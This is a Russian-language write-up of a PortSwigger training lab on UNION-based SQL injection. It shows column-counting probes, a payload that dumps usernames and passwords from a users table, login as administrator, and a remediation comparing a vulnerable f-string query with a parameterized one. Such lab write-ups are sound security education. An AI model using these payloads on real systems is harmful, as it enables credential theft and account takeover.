# SQL Injection: UNION-атака (Извлечение данных из других таблиц)

**Сложность:** Practitioner
**Источник:** PortSwigger Web Security Academy
**Уязвимость:** SQL Injection (UNION-based)

## 🎯 Цель
Использовать оператор `UNION` для извлечения данных (логинов и паролей) из скрытой таблицы `users` и получить доступ к аккаунту администратора.

## 🔍 Разведка
Перед эксплуатацией мы выполнили базовые шаги:
1. **Определение количества колонок:** `ORDER BY 1--` (успех), `ORDER BY 2--` (успех), `ORDER BY 3--` (ошибка). → **2 колонки**.
2. **Поиск текстовой колонки:** `UNION SELECT 'a', NULL--` и `UNION SELECT NULL, 'a'--` работают. → Обе колонки принимают текст.

## ⚔️ Эксплуатация
Зная структуру, мы вытаскиваем данные из скрытой таблицы `users`.

**Payload:**
`category=Lifestyle' UNION SELECT username, password FROM users--`

*Результат: на странице вместо описания товаров отображаются логины и пароли всех пользователей, включая `administrator`.*

После извлечения данных мы используем их для входа в систему под учетной записью администратора.

![Решение лаборатории](./06-union-retrieving-data-solved.png)

## 🛡️ Как это исправить (Remediation)
Использовать параметризованные запросы (Prepared Statements). Внедрение через `UNION` становится невозможным, когда ввод пользователя жестко отделен от структуры SQL-запроса.

*Пример на Python (sqlite3):*
```python
import sqlite3

# УЯЗВИМО:
query = f"SELECT * FROM products WHERE category = '{user_input}'"

# БЕЗОПАСНО:
query = "SELECT * FROM products WHERE category = ?"
cursor.execute(query, (user_input,))
